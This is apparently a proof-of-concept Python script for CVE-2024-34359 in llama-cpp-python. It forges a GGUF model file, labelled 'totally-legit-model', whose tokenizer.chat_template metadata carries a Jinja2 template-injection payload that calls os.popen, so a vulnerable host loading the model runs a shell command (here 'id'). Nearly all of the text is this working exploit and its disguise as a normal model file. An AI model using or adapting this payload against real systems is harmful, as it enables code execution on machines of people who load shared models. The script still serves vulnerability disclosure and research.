#!/usr/bin/env python3
"""
Illustrative: forge a poisoned GGUF model file for CVE-2024-34359.

This shows the *delivery vector*: an attacker publishes a .gguf model whose
`tokenizer.chat_template` metadata field contains a Jinja2 SSTI payload.
llama-cpp-python reads that field verbatim (llama.py: `template =
self.metadata["tokenizer.chat_template"]`) and feeds it to a non-sandboxed
Jinja2 environment, so simply loading the model and asking for a chat
completion runs the attacker's command.

Requires the `gguf` package:  pip install gguf

Note: the file produced here carries valid metadata but no real tensors, so
llama.cpp itself will refuse to fully load it. Its purpose is to demonstrate
how the malicious template is embedded in the exact metadata key that reaches
the vulnerable code. The self-contained proof of the RCE itself is exploit.py,
which drives the real vulnerable Jinja2ChatFormatter directly.
"""

import sys

try:
    from gguf import GGUFWriter
except ImportError:
    sys.exit("Please `pip install gguf` to run this illustrative script.")

MALICIOUS_TEMPLATE = (
    "{{ self.__init__.__globals__.__builtins__"
    ".__import__('os').popen('id').read() }}"
)

OUT = "poisoned-model.gguf"


def main() -> None:
    writer = GGUFWriter(OUT, arch="llama")

    # Minimal, plausible-looking metadata.
    writer.add_name("totally-legit-model")
    writer.add_context_length(2048)

    # The malicious payload, planted in the exact key the library trusts.
    writer.add_string("tokenizer.chat_template", MALICIOUS_TEMPLATE)

    writer.write_header_to_file()
    writer.write_kv_data_to_file()
    writer.close()

    print(f"[+] Wrote {OUT}")
    print(f"[+] tokenizer.chat_template = {MALICIOUS_TEMPLATE}")
    print("[+] On a vulnerable host, loading this model and calling")
    print("    create_chat_completion() would execute `id`.")


if __name__ == "__main__":
    main()
